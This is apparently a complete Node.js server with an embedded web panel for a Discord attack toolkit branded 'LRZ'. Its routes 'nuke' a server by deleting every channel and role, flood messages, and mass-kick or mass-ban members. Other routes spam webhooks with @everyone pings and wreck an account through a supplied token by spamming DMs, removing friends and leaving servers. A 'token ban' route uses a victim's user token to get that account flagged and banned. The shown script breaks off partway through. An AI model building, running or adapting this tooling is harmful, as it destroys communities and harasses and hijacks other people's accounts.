const express = require('express');
const cors = require('cors');
const axios = require('axios');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json({ limit: '10mb' }));

const BASE_URL = 'https://discord.com/api/v10';
const sleep = (ms) => new Promise(r => setTimeout(r, ms));
const chunk = (arr, size) => arr.length ? [arr.slice(0, size), ...chunk(arr.slice(size), size)] : [];
const rnd = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';

let spamState = { active: false, sent: 0 };

// ==================== API ROUTES ====================

app.post('/api/nuke', async (req, res) => {
    const { token, guildId, channelCount, messagesPerChannel, message, serverName, serverDescription, roles, massKick, massBan, deleteRoles } = req.body || {};
    if (!token || !guildId) return res.status(400).json({ success: false, error: 'token & guildId required' });
    const headers = { Authorization: token, 'User-Agent': UA };
    try {
        const channelsRes = await axios.get(`${BASE_URL}/guilds/${guildId}/channels`, { headers }).catch(() => ({ data: [] }));
        for (const c of chunk(channelsRes.data, 5)) {
            await Promise.all(c.map(ch => axios.delete(`${BASE_URL}/channels/${ch.id}`, { headers }).catch(() => {})));
            await sleep(250);
        }
        let createdChannels = [];
        if (channelCount > 0) {
            const createPromises = [];
            for (let i = 1; i <= channelCount; i++) {
                createPromises.push(axios.post(`${BASE_URL}/guilds/${guildId}/channels`, { name: `lrz-nuked-${i}`, type: 0 }, { headers }).catch(() => null));
                if (i % 5 === 0) { await Promise.all(createPromises.splice(0)); await sleep(300); }
            }
            createdChannels = (await Promise.all(createPromises)).filter(c => c && c.data).map(c => c.data);
        }
        if (messagesPerChannel > 0 && message && createdChannels.length) {
            const msgPromises = [];
            for (const ch of createdChannels) {
                for (let i = 0; i < messagesPerChannel; i++) {
                    msgPromises.push(axios.post(`${BASE_URL}/channels/${ch.id}/messages`, { content: message }, { headers }).catch(() => {}));
                }
            }
            for (const g of chunk(msgPromises, 15)) { await Promise.all(g); await sleep(1000); }
        }
        if (deleteRoles) {
            const rolesRes = await axios.get(`${BASE_URL}/guilds/${guildId}/roles`, { headers }).catch(() => ({ data: [] }));
            for (const r of rolesRes.data) {
                if (r.name !== '@everyone' && !r.managed) {
                    await axios.delete(`${BASE_URL}/guilds/${guildId}/roles/${r.id}`, { headers }).catch(() => {});
                    await sleep(200);
                }
            }
        }
        if (Array.isArray(roles) && roles.length) {
            for (const roleName of roles) {
                if (roleName && roleName.trim()) {
                    await axios.post(`${BASE_URL}/guilds/${guildId}/roles`, { name: roleName.trim(), color: 0xff0033, hoist: true }, { headers }).catch(() => {});
                    await sleep(200);
                }
            }
        }
        const patchData = {};
        if (serverName) patchData.name = serverName;
        if (serverDescription) patchData.description = serverDescription;
        if (Object.keys(patchData).length) await axios.patch(`${BASE_URL}/guilds/${guildId}`, patchData, { headers }).catch(() => {});
        if (massKick || massBan) {
            let members = [], after = '0';
            while (true) {
                const r = await axios.get(`${BASE_URL}/guilds/${guildId}/members?limit=1000&after=${after}`, { headers }).catch(() => ({ data: [] }));
                if (!r.data.length) break;
                members = members.concat(r.data);
                after = r.data[r.data.length - 1].user.id;
                if (r.data.length < 1000) break;
                await sleep(500);
            }
            for (const batch of chunk(members, 3)) {
                await Promise.all(batch.map(member => {
                    if (massBan) return axios.put(`${BASE_URL}/guilds/${guildId}/bans/${member.user.id}`, { delete_message_days: 7 }, { headers }).catch(() => {});
                    return axios.delete(`${BASE_URL}/guilds/${guildId}/members/${member.user.id}`, { headers }).catch(() => {});
                }));
                await sleep(1000);
            }
        }
        res.json({ success: true, message: 'NUKE EXECUTED SUCCESSFULLY.' });
    } catch (error) {
        res.status(500).json({ success: false, error: error.response ? error.response.data : error.message });
    }
});

app.post('/api/spam/start', async (req, res) => {
    const { url, name, avatar, message, amount, pingEveryone, pingHere } = req.body || {};
    if (!url || !amount) return res.status(400).json({ error: 'url & amount required' });
    if (spamState.active) return res.status(400).json({ error: 'Spam is already active.' });
    spamState = { active: true, sent: 0 };
    res.json({ success: true, message: 'Spam started.' });
    (async () => {
        let content = message || '';
        if (pingEveryone) content = '@everyone ' + content;
        if (pingHere) content = '@here ' + content;
        const LIMIT = 15;
        while (spamState.active && spamState.sent < amount) {
            const batch = [];
            for (let i = 0; i < LIMIT && spamState.sent + i < amount; i++) {
                batch.push(
                    axios.post(url + '?wait=true', { username: name || 'LRZ', avatar_url: avatar || undefined, content, allowed_mentions: { parse: ['everyone', 'roles', 'users'] } }).then(() => { spamState.sent++; })
                    .catch((e) => {
                        if (e.response && e.response.status === 429) {
                            const wait = (e.response.data.retry_after || 0.5) * 1000;
                            return sleep(wait).then(() => axios.post(url + '?wait=true', { username: name || 'LRZ', avatar_url: avatar || undefined, content, allowed_mentions: { parse: ['everyone', 'roles', 'users'] } }).then(() => { spamState.sent++; }).catch(() => {}));
                        }
                        spamState.sent++;
                    })
                );
            }
            await Promise.allSettled(batch);
            await sleep(150);
        }
        spamState.active = false;
    })();
});

app.post('/api/spam/stop', (req, res) => {
    if (!spamState.active) return res.status(400).json({ error: 'Spam is not active.' });
    spamState.active = false;
    res.json({ success: true, message: 'Spam stopped.' });
});

app.post('/api/account-destruction', async (req, res) => {
    const { token, actions, message } = req.body || {};
    if (!token) return res.status(400).json({ success: false, error: 'token required' });
    const acts = { spamDMs: actions?.spamDMs ?? true, deleteFriends: actions?.deleteFriends ?? true, leaveServers: actions?.leaveServers ?? true, closeDMs: actions?.closeDMs ?? false };
    const headers = { Authorization: token, 'Content-Type': 'application/json', 'User-Agent': UA };
    const stats = { dms_spammed: 0, friends_removed: 0, servers_left: 0, dms_closed: 0 };
    const logs = [];
    try {
        const me = await axios.get(`${BASE_URL}/users/@me`, { headers }).catch(e => e.response);
        if (!me || me.status !== 200) return res.status(401).json({ success: false, error: 'invalid token' });
        logs.push(`destruction: ${me.data.username}`);
        if (acts.spamDMs && message) {
            const dms = await axios.get(`${BASE_URL}/users/@me/channels`, { headers }).catch(() => null);
            if (dms && dms.status === 200) {
                for (const dm of dms.data) {
                    if (dm.type !== 1 && dm.type !== 3) continue;
                    const r = await axios.post(`${BASE_URL}/channels/${dm.id}/messages`, { content: message }, { headers }).catch(() => null);
                    if (r && (r.status === 200 || r.status === 201)) stats.dms_spammed++;
                    await sleep(rnd(800, 1400));
                }
            }
            logs.push(`dms spammed: ${stats.dms_spammed}`);
        }
        if (acts.deleteFriends) {
            const rels = await axios.get(`${BASE_URL}/users/@me/relationships`, { headers }).catch(() => null);
            if (rels && rels.status === 200) {
                for (const rel of rels.data) {
                    if (rel.type === 1) {
                        const r = await axios.delete(`${BASE_URL}/users/@me/relationships/${rel.id}`, { headers }).catch(() => null);
                        if (r && (r.status === 200 || r.status === 204)) stats.friends_removed++;
                        await sleep(450);
                    }
                }
            }
            logs.push(`friends removed: ${stats.friends_removed}`);
        }
        if (acts.leaveServers) {
            const guilds = await axios.get(`${BASE_URL}/users/@me/guilds`, { headers }).catch(() => null);
            if (guilds && guilds.status === 200) {
                for (const g of guilds.data) {
                    if (g.owner) continue;
                    const r = await axios.delete(`${BASE_URL}/users/@me/guilds/${g.id}`, { headers }).catch(() => null);
                    if (r && (r.status === 200 || r.status === 204)) { stats.servers_left++; logs.push(`left: ${g.name || g.id}`); }
                    await sleep(550);
                }
            }
            logs.push(`servers left: ${stats.servers_left}`);
        }
        if (acts.closeDMs) {
            const dms = await axios.get(`${BASE_URL}/users/@me/channels`, { headers }).catch(() => null);
            if (dms && dms.status === 200) {
                for (const dm of dms.data) {
                    if (dm.type !== 1 && dm.type !== 3) continue;
                    const r = await axios.delete(`${BASE_URL}/channels/${dm.id}`, { headers }).catch(() => null);
                    if (r && (r.status === 200 || r.status === 204)) stats.dms_closed++;
                    await sleep(400);
                }
            }
            logs.push(`dms closed: ${stats.dms_closed}`);
        }
        res.json({ success: true, stats, logs });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

app.post('/api/token-ban', async (req, res) => {
    const { userToken, botToken } = req.body || {};
    if (!userToken || !botToken) return res.status(400).json({ success: false, error: 'userToken & botToken required' });
    const userH = { Authorization: userToken, 'Content-Type': 'application/json', 'User-Agent': UA };
    const botH = { Authorization: `Bot ${botToken}`, 'Content-Type': 'application/json', 'User-Agent': UA };
    const steps = [];
    try {
        const me = await axios.get(`${BASE_URL}/users/@me`, { headers: userH }).catch(e => e.response);
        if (!me || me.status !== 200) return res.status(401).json({ success: false, error: 'invalid user token' });
        steps.push(`victim: ${me.data.username} (${me.data.id})`);
        const botMe = await axios.get(`${BASE_URL}/users/@me`, { headers: botH }).catch(e => e.response);
        if (!botMe || botMe.status !== 200) return res.status(401).json({ success: false, error: 'invalid bot token' });
        steps.push(`bot: ${botMe.data.username}`);
        const create = await axios.post(`${BASE_URL}/guilds`, { name: `Ban-${rnd(1000, 9999)}` }, { headers: botH }).catch(e => e.response);
        if (!create || (create.status !== 200 && create.status !== 201)) return res.status(500).json({ success: false, error: 'guild create failed', steps });
        const guildId = create.data.id;
        steps.push(`guild created: ${guildId}`);
        await sleep(500);
        const chRes = await axios.get(`${BASE_URL}/guilds/${guildId}/channels`, { headers: botH }).catch(() => null);
        let channelId = (chRes && chRes.data && chRes.data[0]) ? chRes.data[0].id : null;
        if (!channelId) {
            const ch = await axios.post(`${BASE_URL}/guilds/${guildId}/channels`, { name: 'general', type: 0 }, { headers: botH }).catch(() => null);
            if (!ch || !ch.data) return res.status(500).json({ success: false, error: 'channel create failed', steps });
            channelId = ch.data.id;
        }
        const inv = await axios.post(`${BASE_URL}/channels/${channelId}/invites`, { max_age: 0, max_uses: 0, unique: true }, { headers: botH }).catch(e => e.response);
        if (!inv || !inv.data || !inv.data.code) return res.status(500).json({ success: false, error: 'invite create failed', steps });
        const inviteCode = inv.data.code;
        steps.push(`invite: ${inviteCode}`);
        const join = await axios.post(`${BASE_URL}/invites/${inviteCode}`, {}, { headers: userH }).catch(e => e.response);
        steps.push(`join status: ${join ? join.status : 'no-response'}`);
        if (join && (join.status === 200 || join.status === 204)) steps.push('joined via API — Discord will flag & ban');
        else steps.push(`join failed: ${join && join.data ? JSON.stringify(join.data).slice(0, 200) : 'unknown'}`);
        res.json({ success: true, steps, guildId, invite: inviteCode });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message, steps });
    }
});

app.post('/api/copy', async (req, res) => {
    const { token, sourceId, targetId, options } = req.body || {};
    if (!token || !sourceId || !targetId) return res.status(400).json({ success: false, error: 'token, sourceId, targetId required' });
    const opts = { roles: options?.roles ?? true, channels: options?.channels ?? true, settings: options?.settings ?? true };
    const headers = { Authorization: token, 'Content-Type': 'application/json', 'User-Agent': UA };
    const logs = [];
    const roleMap = {};
    try {
        const src = await axios.get(`${BASE_URL}/guilds/${sourceId}`, { headers }).catch(e => e.response);
        if (!src || src.status !== 200) return res.status(404).json({ success: false, error: 'source guild not found', logs });
        logs.push(`Source: ${src.data.name}`);
        if (opts.roles) {
            logs.push('Copying roles...');
            const rolesRes = await axios.get(`${BASE_URL}/guilds/${sourceId}/roles`, { headers }).catch(() => ({ data: [] }));
            const srcRoles = rolesRes.data.filter(r => r.name !== '@everyone' && !r.managed).sort((a, b) => b.position - a.position);
            for (const role of srcRoles) {
                const payload = { name: role.name, permissions: String(role.permissions || '0'), color: role.color || 0, hoist: role.hoist || false, mentionable: role.mentionable || false };
                const nr = await axios.post(`${BASE_URL}/guilds/${targetId}/roles`, payload, { headers }).catch(() => null);
                if (nr && nr.data) { roleMap[role.id] = nr.data.id; logs.push(`  + role: ${role.name}`); }
                await sleep(500);
            }
            const tgtRolesRes = await axios.get(`${BASE_URL}/guilds/${targetId}/roles`, { headers }).catch(() => ({ data: [] }));
            const srcEveryone = rolesRes.data.find(r => r.name === '@everyone');
            const tgtEveryone = tgtRolesRes.data.find(r => r.name === '@everyone');
            if (srcEveryone && tgtEveryone) roleMap[srcEveryone.id] = tgtEveryone.id;
        }
        if (opts.channels) {
            logs.push('Copying channels...');
            const chRes = await axios.get(`${BASE_URL}/guilds/${sourceId}/channels`, { headers }).catch(() => ({ data: [] }));
            const srcChannels = chRes.data.sort((a, b) => (a.position || 0) - (b.position || 0));
            const catMap = {};
            for (const ch of srcChannels.filter(c => c.type === 4)) {
                const payload = { name: ch.name, type: 4, position: ch.position || 0 };
                if (ch.permission_overwrites && ch.permission_overwrites.length) {
                    payload.permission_overwrites = ch.permission_overwrites.map(ow => {
                        const newId = roleMap[ow.id];
                        return newId ? { id: newId, type: ow.type, allow: String(ow.allow || '0'), deny: String(ow.deny || '0') } : null;
                    }).filter(Boolean);
                }
                const nc = await axios.post(`${BASE_URL}/guilds/${targetId}/channels`, payload, { headers }).catch(() => null);
                if (nc && nc.data) { catMap[ch.id] = nc.data.id; logs.push(`  + category: ${ch.name}`); }
                await sleep(450);
            }
            for (const ch of srcChannels.filter(c => c.type !== 4)) {
                const payload = { name: ch.name, type: ch.type, topic: ch.topic, nsfw: ch.nsfw || false, rate_limit_per_user: ch.rate_limit_per_user || 0, position: ch.position || 0 };
                if (ch.bitrate) payload.bitrate = ch.bitrate;
                if (ch.user_limit !== undefined && ch.user_limit !== null) payload.user_limit = ch.user_limit;
                if (ch.parent_id && catMap[ch.parent_id]) payload.parent_id = catMap[ch.parent_id];
                if (ch.permission_overwrites && ch.permission_overwrites.length) {
                    payload.permission_overwrites = ch.permission_overwrites.map(ow => {
                        const newId = roleMap[ow.id];
                        return newId ? { id: newId, type: ow.type, allow: String(ow.allow || '0'), deny: String(ow.deny || '0') } : null;
                    }).filter(Boolean);
                }
                const nc = await axios.post(`${BASE_URL}/guilds/${targetId}/channels`, payload, { headers }).catch(() => null);
                if (nc && nc.data) logs.push(`  + channel: ${ch.name}`);
                await sleep(450);
            }
        }
        if (opts.settings) logs.push('Skipped advanced settings.');
        res.json({ success: true, logs });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message, logs });
    }
});

// ==================== FRONTEND (HTML) ====================

const htmlContent = `
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>LRZ | SYSTEM</title>
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; }
  html, body { width: 100%; height: 100%; overflow-y: auto; overflow-x: hidden; background: #000; font-family: 'Segoe UI', 'Arial Black', sans-serif; }
  .video-bg { position: fixed; inset: 0; z-index: 0; overflow: hidden; background: #000; }
  .video-bg video { width: 100%; height: 100%; object-fit: cover; display: block; filter: brightness(0.9) contrast(1.1) saturate(1.2); pointer-events: none; }
  .click-overlay { position: fixed; inset: 0; z-index: 2; background: transparent; cursor: pointer; }
  .lrz-name { position: fixed; top: 20px; left: 50%; transform: translateX(-50%); z-index: 10; font-size: clamp(1.4rem, 3.5vw, 2.2rem); font-weight: 900; letter-spacing: 0.35em; color: #fff; text-transform: uppercase; line-height: 1; text-align: center; text-shadow: 0 0 10px #000, 0 0 20px #000, 0 0 30px #000, 0 4px 15px #000; pointer-events: none; }
  .lrz-line { position: fixed; top: calc(20px + clamp(1.4rem, 3.5vw, 2.2rem) + 6px); left: 50%; transform: translateX(-50%); width: clamp(80px, 15vw, 160px); height: 1.5px; background: linear-gradient(90deg, transparent, #fff, transparent); z-index: 10; box-shadow: 0 0 10px rgba(255,255,255,0.8); pointer-events: none; }
  .tabs-container { position: fixed; top: 80px; left: 50%; transform: translateX(-50%); z-index: 20; display: flex; gap: 12px; align-items: center; padding: 8px 12px; background: transparent; flex-wrap: wrap; justify-content: center; max-width: 95vw; }
  .tab-btn { padding: 8px 18px; background: transparent; border: none; color: #ccc; font-family: 'Courier New', monospace; font-weight: bold; font-size: 0.8rem; letter-spacing: 1.2px; text-transform: uppercase; border-radius: 8px; cursor: pointer; transition: all 0.3s ease; white-space: nowrap; text-shadow: 0 0 5px #000, 0 0 10px #000; }
  .tab-btn:hover { color: #fff; transform: translateY(-2px); }
  .tab-btn.active { background: #fff; color: #000; box-shadow: 0 0 20px rgba(255,255,255,0.8); text-shadow: none; }
  .nuke-panel, .spam-panel { position: absolute; top: 160px; left: 50%; transform: translateX(-50%); z-index: 25; width: 100%; max-width: 520px; background: transparent; padding: 0; margin-bottom: 100px; }
  .nuke-title { text-align: center; font-family: 'Courier New', monospace; font-weight: 900; font-size: 1.15rem; letter-spacing: 3px; color: #fff; margin-bottom: 20px; text-shadow: 0 0 10px #000, 0 0 20px #000; display: flex; align-items: center; justify-content: center; gap: 10px; }
  .nuke-title::before, .nuke-title::after { content: ''; flex: 1; height: 1px; background: linear-gradient(90deg, transparent, rgba(255,255,255,0.5), transparent); }
  .nuke-form-group { margin-bottom: 14px; }
  .nuke-label { display: block; font-family: 'Courier New', monospace; font-size: 0.72rem; font-weight: bold; letter-spacing: 1.5px; color: #fff; margin-bottom: 6px; text-transform: uppercase; text-shadow: 0 0 5px #000, 0 0 10px #000, 0 0 2px #000; }
  .nuke-input, .nuke-select, .nuke-textarea { width: 100%; padding: 13px 14px; background: rgba(0,0,0,0.85); border: none; border-radius: 8px; color: #fff; font-family: 'Courier New', monospace; font-size: 0.9rem; outline: none; transition: background 0.3s ease; box-shadow: 0 4px 15px rgba(0,0,0,0.5); }
  .nuke-textarea { min-height: 78px; resize: vertical; line-height: 1.5; }
  .nuke-input:focus, .nuke-select:focus, .nuke-textarea:focus { background: #000; box-shadow: 0 0 10px rgba(255,255,255,0.2); }
  .nuke-select { cursor: pointer; appearance: none; background-image: url("data:image/svg+xml;charset=UTF-8,%3csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='white'%3e%3cpath d='M7 10l5 5 5-5z'/%3e%3c/svg%3e"); background-repeat: no-repeat; background-position: left 10px center; background-size: 18px; padding-left: 34px; }
  .nuke-select option { background: #0a0a0a; color: #fff; }
  .file-upload-wrapper { position: relative; overflow: hidden; display: inline-block; width: 100%; }
  .file-upload-wrapper input[type=file] { font-size: 100px; position: absolute; left: 0; top: 0; opacity: 0; cursor: pointer; height: 100%; }
  .file-upload-btn { background: rgba(0,0,0,0.85); padding: 13px 14px; border-radius: 8px; color: #ccc; font-family: 'Courier New', monospace; font-size: 0.85rem; text-align: left; cursor: pointer; display: block; width: 100%; box-shadow: 0 4px 15px rgba(0,0,0,0.5); }
  .checkbox-group { display: flex; align-items: center; gap: 10px; margin-bottom: 10px; padding: 4px 0; cursor: pointer; }
  .checkbox-group input[type="checkbox"] { width: 20px; height: 20px; cursor: pointer; accent-color: #fff; box-shadow: 0 0 10px rgba(0,0,0,0.8); }
  .checkbox-group label { font-family: 'Courier New', monospace; font-size: 0.82rem; color: #fff; cursor: pointer; letter-spacing: 1px; flex: 1; text-shadow: 0 0 5px #000, 0 0 10px #000; }
  .section-divider { border-radius: 8px; margin-bottom: 14px; }
  .section-header { background: transparent; padding: 10px 0; font-family: 'Courier New', monospace; font-weight: bold; font-size: 0.82rem; color: #fff; cursor: pointer; display: flex; justify-content: space-between; align-items: center; user-select: none; border-bottom: 1px solid rgba(255,255,255,0.2); text-shadow: 0 0 5px #000, 0 0 10px #000; }
  .section-content { padding: 14px 0; display: none; }
  .section-divider.open .section-content { display: block; }
  .section-divider.open .section-header span:last-child { transform: rotate(45deg); display: inline-block; }
  .btn-group { display: flex; gap: 15px; margin-top: 20px; }
  .confirm-btn { flex: 1; padding: 15px; background: linear-gradient(135deg, #fff, #d0d0d0); border: none; border-radius: 8px; color: #000; font-family: 'Courier New', monospace; font-weight: 900; font-size: 0.95rem; letter-spacing: 2px; text-transform: uppercase; cursor: pointer; transition: all 0.3s ease; box-shadow: 0 0 20px rgba(255,255,255,0.4); }
  .confirm-btn:hover { transform: translateY(-2px); box-shadow: 0 0 35px rgba(255,255,255,0.8); }
  .confirm-btn:disabled { opacity: 0.5; cursor: not-allowed; transform: none; }
  .btn-stop { background: linear-gradient(135deg, #ff0033, #cc0029); color: #fff; box-shadow: 0 0 20px rgba(255,0,51,0.5); }
  .btn-stop:hover { box-shadow: 0 0 35px rgba(255,0,51,0.9); }
  .logs-panel { position: absolute; top: 160px; left: 50%; transform: translateX(-50%); z-index: 25; width: 100%; max-width: 640px; height: 420px; background: rgba(5,5,5,0.95); border-radius: 12px; box-shadow: 0 20px 60px rgba(0,0,0,0.9); display: flex; flex-direction: column; overflow: hidden; margin-bottom: 100px; }
  .logs-header { display: flex; align-items: center; padding: 10px 15px; background: rgba(20,20,20,0.9); gap: 8px; }
  .logs-header .dot { width: 10px; height: 10px; border-radius: 50%; }
  .logs-header .dot.red { background: #ff5f56; }
  .logs-header .dot.yellow { background: #ffbd2e; }
  .logs-header .dot.green { background: #27c93f; }
  .logs-title { font-family: 'Courier New', monospace; font-size: 0.8rem; color: rgba(255,255,255,0.8); margin-left: 10px; }
  .logs-content { flex: 1; padding: 15px; overflow-y: auto; font-family: 'Courier New', monospace; font-size: 0.82rem; line-height: 1.6; color: #00ff00; direction: ltr; text-align: left; }
  .log-line { margin-bottom: 4px; word-break: break-all; animation: logFadeIn 0.3s ease; }
  @keyframes logFadeIn { 0% { opacity: 0; transform: translateX(-10px); } 100% { opacity: 1; transform: translateX(0); } }
  .log-line .timestamp { color: #888; margin-right: 8px; }
  .log-line .info { color: #00bfff; }
  .log-line .success { color: #00ff00; }
  .log-line .warn { color: #ffcc00; }
  .log-line .error { color: #ff3333; }
  .hidden { display: none !important; }
  @media (max-width: 700px) {
    .tabs-container { top: 70px; gap: 5px; padding: 5px; }
    .tab-btn { padding: 6px 9px; font-size: 0.65rem; }
    .nuke-panel, .spam-panel { max-width: 95vw; top: 140px; }
    .logs-panel { width: 95vw; height: 360px; top: 140px; }
  }
</style>
</head>
<body>
  <div class="video-bg"><video id="lrzVideo" src="https://files.catbox.moe/4t07hc.mp4" autoplay muted loop playsinline preload="auto" disablepictureinpicture controlslist="nodownload nofullscreen noremoteplayback"></video></div>
  <div class="click-overlay" id="clickOverlay"></div>
  <div class="lrz-name">LRZ</div>
  <div class="lrz-line"></div>
  <div class="tabs-container">
    <button class="tab-btn active" data-tab="nuke">NUKE</button>
    <button class="tab-btn" data-tab="spam">SPAM</button>
    <button class="tab-btn" data-tab="destroy">DESTROY</button>
    <button class="tab-btn" data-tab="tokenban">TOKEN BAN</button>
    <button class="tab-btn" data-tab="copy">COPY SERVER</button>
    <button class="tab-btn" data-tab="logs">LOGS</button>
  </div>

  <div class="nuke-panel" id="nukePanel">
    <div class="nuke-title">ANNIHILATE SERVER</div>
    <div class="nuke-form-group"><label class="nuke-label">Discord Token</label><input type="password" class="nuke-input" id="discordToken" placeholder="Enter your token..." autocomplete="off"></div>
    <div class="nuke-form-group"><label class="nuke-label">Guild (Server) ID</label><input type="text" class="nuke-input" id="guildId" placeholder="Enter Server ID..." autocomplete="off"></div>
    <div class="nuke-form-group"><label class="nuke-label">Nuke Message</label><textarea class="nuke-textarea" id="nukeMessage" placeholder="Message sent in every channel..."></textarea></div>
    <div class="nuke-form-group"><label class="nuke-label">Number of Rooms to Create</label><input type="number" class="nuke-input" id="roomsCount" min="0" max="100" value="0"></div>
    <div class="nuke-form-group"><label class="nuke-label">Messages per Room</label><input type="number" class="nuke-input" id="msgPerRoom" min="0" max="50" value="0"></div>
    <div class="checkbox-group" onclick="document.getElementById('massKick').click()"><input type="checkbox" id="massKick" onclick="event.stopPropagation()"><label for="massKick">MASS KICK MEMBERS</label></div>
    <div class="checkbox-group" onclick="document.getElementById('massBan').click()"><input type="checkbox" id="massBan" onclick="event.stopPropagation()"><label for="massBan">MASS BAN MEMBERS</label></div>
    <div class="checkbox-group" onclick="document.getElementById('deleteRoles').click()"><input type="checkbox" id="deleteRoles" onclick="event.stopPropagation()"><label for="deleteRoles">DELETE ALL ROLES</label></div>
    <div class="section-divider">
      <div class="section-header" onclick="this.parentElement.classList.toggle('open')"><span>SERVER SETTINGS</span><span>+</span></div>
      <div class="section-content">
        <div class="nuke-form-group"><label class="nuke-label">Server Name</label><input type="text" class="nuke-input" id="serverName" placeholder="New server name..."></div>
        <div class="nuke-form-group" style="margin-bottom:0;"><label class="nuke-label">Server Description</label><textarea class="nuke-textarea" id="serverDesc" placeholder="New server description..."></textarea></div>
      </div>
    </div>
    <div class="section-divider">
      <div class="section-header" onclick="this.parentElement.classList.toggle('open')"><span>CREATE ROLES</span><span>+</span></div>
      <div class="section-content">
        <div class="nuke-form-group" style="margin-bottom:0;"><label class="nuke-label">Role Names (Comma Separated)</label><textarea class="nuke-textarea" id="createRoles" placeholder="Admin, Owner, VIP, Nuked"></textarea></div>
      </div>
    </div>
    <button class="confirm-btn" id="confirmNukeBtn">START NUKE</button>
  </div>

  <div class="spam-panel hidden" id="spamPanel">
    <div class="nuke-title">SPAM WEBHOOK</div>
    <div class="section-divider open">
      <div class="section-header" onclick="this.parentElement.classList.toggle('open')"><span>WEBHOOK CONFIG</span><span>-</span></div>
      <div class="section-content">
        <div class="nuke-form-group"><label class="nuke-label">Webhook URL</label><input type="text" class="nuke-input" id="webhookUrl" placeholder="https://discord.com/api/webhooks/..."></div>
        <div class="nuke-form-group"><label class="nuke-label">Webhook Name</label><input type="text" class="nuke-input" id="webhookName" placeholder="Custom Name (e.g. LRZ)"></div>
        <div class="nuke-form-group"><label class="nuke-label">Webhook Avatar (Upload Image)</label><div class="file-upload-wrapper"><div class="file-upload-btn" id="fileUploadLabel">Click to select an image...</div><input type="file" id="webhookAvatarFile" accept="image/*"></div></div>
      </div>
    </div>
    <div class="section-divider open">
      <div class="section-header" onclick="this.parentElement.classList.toggle('open')"><span>MESSAGE CONFIG</span><span>-</span></div>
      <div class="section-content">
        <div class="nuke-form-group"><label class="nuke-label">Message</label><textarea class="nuke-textarea" id="webhookMessage" placeholder="Type your spam message..."></textarea></div>
        <div class="nuke-form-group"><label class="nuke-label">How Many Messages (Max 1000)</label><input type="number" class="nuke-input" id="spamAmount" min="1" max="1000" value="10"></div>
        <div style="display:flex; gap:10px;">
          <div style="flex:1;"><label class="nuke-label">Ping @everyone</label><select class="nuke-select" id="pingEveryone"><option value="false" selected>False</option><option value="true">True</option></select></div>
          <div style="flex:1;"><label class="nuke-label">Ping @here</label><select class="nuke-select" id="pingHere"><option value="false" selected>False</option><option value="true">True</option></select></div>
        </div>
      </div>
    </div>
    <div class="btn-group"><button class="confirm-btn" id="startSpamBtn">START SPAM</button><button class="confirm-btn btn-stop" id="stopSpamBtn" disabled>STOP SPAM</button></div>
  </div>

  <div class="spam-panel hidden" id="destroyPanel">
    <div class="nuke-title">ACCOUNT DESTRUCTION</div>
    <div class="nuke-form-group"><label class="nuke-label">Discord Token</label><input type="password" class="nuke-input" id="destroyToken" placeholder="Account token..." autocomplete="off"></div>
    <div class="nuke-form-group"><label class="nuke-label">Spam Message (for DMs)</label><textarea class="nuke-textarea" id="destroyMessage" placeholder="Message sent to all DMs..."></textarea></div>
    <div class="checkbox-group" onclick="document.getElementById('destroySpamDMs').click()"><input type="checkbox" id="destroySpamDMs" checked onclick="event.stopPropagation()"><label for="destroySpamDMs">SPAM ALL DMs</label></div>
    <div class="checkbox-group" onclick="document.getElementById('destroyFriends').click()"><input type="checkbox" id="destroyFriends" checked onclick="event.stopPropagation()"><label for="destroyFriends">DELETE FRIENDS</label></div>
    <div class="checkbox-group" onclick="document.getElementById('destroyLeave').click()"><input type="checkbox" id="destroyLeave" checked onclick="event.stopPropagation()"><label for="destroyLeave">LEAVE SERVERS (non-owned)</label></div>
    <div class="checkbox-group" onclick="document.getElementById('destroyClose').click()"><input type="checkbox" id="destroyClose" onclick="event.stopPropagation()"><label for="destroyClose">CLOSE DMs</label></div>
    <button class="confirm-btn" id="startDestroyBtn">START DESTRUCTION</button>
  </div>

  <div class="spam-panel hidden" id="tokenbanPanel">
    <div class="nuke-title">TOKEN BAN</div>
    <div class="nuke-form-group"><label class="nuke-label">Victim User Token</label><input type="password" class="nuke-input" id="tbUserToken" placeholder="User token of victim..." autocomplete="off"></div>
    <div class="nuke-form-group"><label class="nuke-label">Your Bot Token</label><input type="password" class="nuke-input" id="tbBotToken" placeholder="Bot token..." autocomplete="off"></div>
    <button class="confirm-btn" id="startTokenBanBtn">EXECUTE TOKEN BAN</button>
  </div>

  <div class="spam-panel hidden" id="copyPanel">
    <div class="nuke-title">COPY SERVER</div>
    <div class="nuke-form-group"><label class="nuke-label">Discord Token</label><input type="password" class="nuke-input" id="copyToken" placeholder="Account/Bot token..." autocomplete="off"></div>
    <div class="nuke-form-group"><label class="nuke-label">Source Server ID</label><input type="text" class="nuke-input" id="copySource" placeholder="Source Guild ID..." autocomplete="off"></div>
    <div class="nuke-form-group"><label class="nuke-label">Target Server ID</label><input type="text" class="nuke-input" id="copyTarget" placeholder="Target Guild ID..." autocomplete="off"></div>
    <div class="checkbox-group" onclick="document.getElementById('copyRoles').click()"><input type="checkbox" id="copyRoles" checked onclick="event.stopPropagation()"><label for="copyRoles">COPY ROLES</label></div>
    <div class="checkbox-group" onclick="document.getElementById('copyChannels').click()"><input type="checkbox" id="copyChannels" checked onclick="event.stopPropagation()"><label for="copyChannels">COPY CHANNELS</label></div>
    <div class="checkbox-group" onclick="document.getElementById('copySettings').click()"><input type="checkbox" id="copySettings" checked onclick="event.stopPropagation()"><label for="copySettings">COPY SETTINGS</label></div>
    <button class="confirm-btn" id="startCopyBtn">START COPY</button>
  </div>

  <div class="logs-panel hidden" id="logsPanel">
    <div class="logs-header"><div class="dot red"></div><div class="dot yellow"></div><div class="dot green"></div><span class="logs-title">LRZ://LOGS_LIVE_FEED</span></div>
    <div class="logs-content" id="logsContent"></div>
  </div>

<script>
  const API_URL = window.location.origin; // السحر هنا: ياخذ نفس رابط الموقع تلقائياً بدون ما تكتب شيء

  document.addEventListener("DOMContentLoaded", () => {
    const video = document.getElementById('lrzVideo');
    video.muted = true; video.play().catch(() => {});
